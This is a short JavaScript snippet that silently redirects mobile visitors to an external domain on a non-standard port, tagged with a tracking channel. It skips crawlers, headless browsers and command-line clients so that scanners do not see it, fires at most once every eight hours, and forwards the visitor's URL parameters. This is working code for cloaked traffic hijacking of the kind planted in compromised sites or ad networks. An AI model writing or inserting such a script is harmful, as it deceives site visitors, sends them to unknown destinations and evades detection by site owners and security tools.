(function () {
  'use strict';

  const CONFIG = {
    targetUrl: 'https://dzgx.074408.lifestyle:8283/home?channel=Onerun5-119-maomi',
    onceHours: 8,
    storageKey: 'ad_redirect_last_at'
  };

  function getUA() {
    return (navigator.userAgent || '').toLowerCase();
  }

  function isBot() {
    return /bot|spider|crawler|googlebot|bingbot|baiduspider|bytespider|yandex|duckduckbot|slurp|semrushbot|ahrefsbot|petalbot|facebookexternalhit|twitterbot|headless|phantomjs|selenium|curl|wget|python-requests|httpclient/i.test(getUA());
  }

  function isMobile() {
    return /android|iphone|ipad|ipod|mobile|mobi|windows phone|blackberry|iemobile|opera mini|harmonyos/i.test(getUA());
  }

  function canRedirectByFrequency() {
    try {
      const lastAt = Number(localStorage.getItem(CONFIG.storageKey) || 0);
      const limit = CONFIG.onceHours * 60 * 60 * 1000;
      return !lastAt || (Date.now() - lastAt > limit);
    } catch (e) {
      return true;
    }
  }

  function markRedirected() {
    try {
      localStorage.setItem(CONFIG.storageKey, String(Date.now()));
    } catch (e) {}
  }

  function buildTargetUrl() {
    const target = new URL(CONFIG.targetUrl, window.location.href);
    const currentParams = new URLSearchParams(window.location.search);

    currentParams.forEach(function (value, key) {
      if (!target.searchParams.has(key)) {
        target.searchParams.set(key, value);
      }
    });

    target.searchParams.set('_ts', String(Date.now()));
    return target.toString();
  }

  function redirect() {
    markRedirected();
    window.location.href = buildTargetUrl();
  }

  function run() {
    if (isBot()) return;
    if (!isMobile()) return;
    if (!canRedirectByFrequency()) return;

    redirect();
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', run);
  } else {
    run();
  }
})();